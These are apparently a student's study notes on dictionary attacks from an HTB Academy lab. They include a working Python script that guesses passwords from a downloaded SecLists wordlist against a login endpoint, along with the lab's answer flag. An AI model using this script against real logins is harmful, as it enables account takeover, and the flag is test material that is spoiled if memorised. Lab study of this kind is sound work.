# Dictionary Attacks: Study Notes

> Source: HTB Academy, Login Brute Forcing (Dictionary Attacks)
> Status: first pass. See the "To Work On" section at the bottom.

---

## 1. Why Dictionary Attacks Exist

- Pure brute force can be **time-consuming and resource-intensive**, especially against complex passwords.
- Dictionary attacks exploit a simple human truth: people pick **memorable** passwords over **secure** ones.
- Despite warnings, people still use dictionary words, common phrases, names, or guessable patterns → predictable → crackable.

### Success depends on wordlist quality
- A **well-crafted, targeted wordlist** beats a generic one.
- Example: for a gamer-focused system, a gaming-jargon wordlist outperforms a generic dictionary.
- The closer the wordlist matches the target's likely choices, the higher the success rate.
- At its core: exploiting **human psychology and common password habits** to skip an impractically long brute-force search.

---

## 2. Brute Force vs. Dictionary Attack

| Feature | Dictionary Attack | Brute Force Attack | Explanation |
|---|---|---|---|
| **Efficiency** | Faster, more resource-efficient | Can be extremely time/resource-intensive | Dictionary narrows the search space vs. trying everything |
| **Targeting** | Highly adaptable to a specific target/system | No inherent targeting | Wordlists can include company name, employee names, etc. |
| **Effectiveness** | Excellent against weak/common passwords | Effective against *all* passwords, given enough time | If the password is in the list, it's found fast. Brute force works but can be impractical |
| **Limitations** | Fails against complex, randomly generated passwords | Often impractical for long/complex passwords | Truly random passwords won't appear in any dictionary; brute force combos become astronomical |

### Quick takeaway
- **Methodology is the core difference**: brute force = exhaustive generation; dictionary = pre-compiled candidate list.
- Dictionary attacks trade **completeness** for **speed and efficiency** against realistic human password choices.

---

## 3. Targeted Wordlist Example

Scenario: attacking a company's employee login portal. A specialized wordlist might include:

- Commonly used weak passwords (`password123`, `qwerty`)
- The company name and variations
- Names of employees or departments
- Industry-specific jargon

→ This significantly raises success odds vs. a purely random brute-force attempt.

---

## 4. Building and Sourcing Wordlists

| Source Type | Description |
|---|---|
| **Publicly available lists** | Freely accessible online; leaked-credential collections; e.g. SecLists repository |
| **Custom-built lists** | Crafted from reconnaissance data (target's interests, hobbies, personal info) |
| **Specialized lists** | Tailored to an industry, application, or specific company |
| **Pre-existing/bundled lists** | Shipped with pentesting distros, e.g. `rockyou.txt` on ParrotSec |

### Useful wordlists for login brute-forcing

| Wordlist | Description | Typical Use | Source |
|---|---|---|---|
| `rockyou.txt` | Millions of leaked passwords from the RockYou breach | General password brute forcing | RockYou breach dataset |
| `top-usernames-shortlist.txt` | Concise list of the most common usernames | Quick username brute forcing | SecLists |
| `xato-net-10-million-usernames.txt` | 10 million usernames | Thorough username brute forcing | SecLists |
| `2023-200_most_used_passwords.txt` | 200 most commonly used passwords (2023) | Targeting reused passwords | SecLists |
| `Default-Credentials/default-passwords.txt` | Default username/password combos for routers, software, devices | Trying default credentials | SecLists |

---

## 5. Hands-On: Dictionary Attack Script

### Scenario
- Target app exposes a `/dictionary` endpoint (POST).
- Script downloads a real wordlist (500 common/weak passwords) and tries each one.
- Correct password → success response + flag.

### Script: `dictionary-solver.py`

```python
import requests

ip = "127.0.0.1"  # Change this to your instance IP address
port = 1234       # Change this to your instance port number

# Download a list of common passwords from the web and split it into lines
passwords = requests.get("https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Passwords/Common-Credentials/500-worst-passwords.txt").text.splitlines()

# Try each password from the list
for password in passwords:
    print(f"Attempted password: {password}")

    # Send a POST request to the server with the password
    response = requests.post(f"http://{ip}:{port}/dictionary", data={'password': password})

    # Check if the server responds with success and contains the 'flag'
    if response.ok and 'flag' in response.json():
        print(f"Correct password found: {password}")
        print(f"Flag: {response.json()['flag']}")
        break
```

### How it works
1. **Downloads the wordlist** directly from SecLists via `requests.get(...)`, splits into lines (`.splitlines()`).
2. **Iterates** through each password candidate.
3. Sends a **POST** request (note: POST with `data=`, not GET with query params like the PIN script) to `/dictionary` with the password as form data.
4. Checks `response.ok` (status 200) **and** `'flag'` present in the JSON.
5. On match: prints the password and flag, then stops.

### Example output
```
Attempted password: turtle
Attempted password: tiffany
Attempted password: golf
Attempted password: bear
Attempted password: tiger
Correct password found: ...
Flag: HTB{...}
```

### Usage
- Update `ip` and `port`.
- Run with: `python3 dictionary-solver.py`

> **Contrast with the PIN script (previous section):** that one used `requests.get()` with a query parameter over a fixed numeric range (0000–9999). This one uses `requests.post()` with form data over a downloaded wordlist. Good pattern to internalize: **GET + query param** for simple param-based endpoints vs. **POST + form data** for login-style endpoints.

---

## 6. Key Terms (Glossary)

- **Wordlist / dictionary**: pre-compiled list of candidate passwords or usernames
- **Form data**: key-value data sent in the body of a POST request (`data={...}` in `requests`)
- **SecLists**: widely used repository of wordlists for security testing
- **RockYou breach**: 2009 data breach that produced the famous `rockyou.txt` wordlist
- **Reconnaissance (recon)**: info-gathering phase used to build custom/targeted wordlists
- **Search space**: all the candidates an attack method will try

---

## 7. To Work On

- [ ] Run `dictionary-solver.py` against the HTB lab instance and capture the flag
- [ ] Explore SecLists repo structure — find and browse the wordlists listed above
- [ ] Practice building a small **custom wordlist** from fake "recon" data (company name, employee names)
- [ ] Compare runtime: PIN brute force (10,000 GET requests) vs. dictionary attack (500 POST requests)
- [ ] Learn `requests.post()` vs `requests.get()` differences in more depth (data vs params vs json)
- [ ] Try modifying the script to also report total time taken and number of attempts made

## 8. My Notes

Question 1
After successfully brute-forcing the target using the script, what is the full flag the script returns?
> nano dictionary-solver.py
> python3 dictionary-solver.py
answer : HTB{Brut3_F0rc3_M4st3r}


